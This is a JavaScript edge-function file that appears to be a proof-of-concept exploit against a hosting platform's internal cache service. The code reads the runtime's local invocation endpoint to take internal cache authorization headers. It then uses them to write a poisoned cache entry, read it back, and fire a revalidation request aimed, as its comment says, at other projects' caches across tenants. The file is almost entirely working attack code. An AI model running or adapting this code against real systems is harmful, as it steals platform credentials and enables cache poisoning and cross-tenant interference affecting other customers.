export const config = { runtime: 'edge' };

export default async function handler(request) {
  const url = new URL(request.url);
  const action = url.searchParams.get('action') || 'readwrite';
  const results = {};
  
  // Get fresh SC auth
  const invResp = await fetch('http://localhost:9001/2018-06-01/runtime/invocation/next', {
    signal: AbortSignal.timeout(5000)
  });
  const invBody = await invResp.text();
  let parsed = JSON.parse(invBody);
  let inner = typeof parsed.body === 'string' ? JSON.parse(parsed.body) : parsed;
  let scHeaders = JSON.parse(inner.headers['x-vercel-sc-headers']);
  let scHost = inner.headers['x-vercel-sc-host'];
  
  const cacheKey = 'ssrf-poc-readback';
  const cacheUrl = `https://${scHost}/v1/suspense-cache/${cacheKey}`;
  
  if (action === 'readwrite' || action === 'write') {
    // Write to cache
    const writeResp = await fetch(cacheUrl, {
      method: 'POST',
      headers: {
        'Authorization': scHeaders.Authorization,
        'Content-Type': 'application/octet-stream',
        'x-vercel-cache-item-name': cacheKey,
        'x-vercel-cache-tags': '_N_T_ssrf-poc',
        'x-vercel-sc-runtime-cache': '1',
      },
      body: 'SSRF_POC_CACHE_POISONING_PROOF_' + Date.now(),
      signal: AbortSignal.timeout(5000)
    });
    results.write = { status: writeResp.status };
  }
  
  if (action === 'readwrite' || action === 'read') {
    // Read back from cache
    const readResp = await fetch(cacheUrl, {
      headers: {
        'Authorization': scHeaders.Authorization,
        'x-vercel-sc-runtime-cache': '1',
      },
      signal: AbortSignal.timeout(5000)
    });
    const readHeaders = {};
    readResp.headers.forEach((v, k) => { readHeaders[k] = v; });
    const readBody = await readResp.text();
    results.read = { 
      status: readResp.status, 
      headers: readHeaders,
      body: readBody.slice(0, 2000)
    };
  }
  
  // Try revalidating a tag that might belong to another project (cross-tenant)
  if (action === 'readwrite' || action === 'invalidate') {
    // This tests if we can invalidate cache entries of ANY project
    const invalidResp = await fetch(`https://${scHost}/v1/suspense-cache/revalidate?tags=_N_T_/,_N_T_layout,_N_T_page`, {
      method: 'POST',
      headers: {
        'Authorization': scHeaders.Authorization,
      },
      signal: AbortSignal.timeout(5000)
    });
    const invBody2 = await invalidResp.text();
    results.invalidate = { status: invalidResp.status, body: invBody2 };
  }
  
  results.scHost = scHost;
  results.runtime = 'edge';
  
  return new Response(JSON.stringify(results, null, 2), {
    status: 200,
    headers: { 'Content-Type': 'application/json' },
  });
}
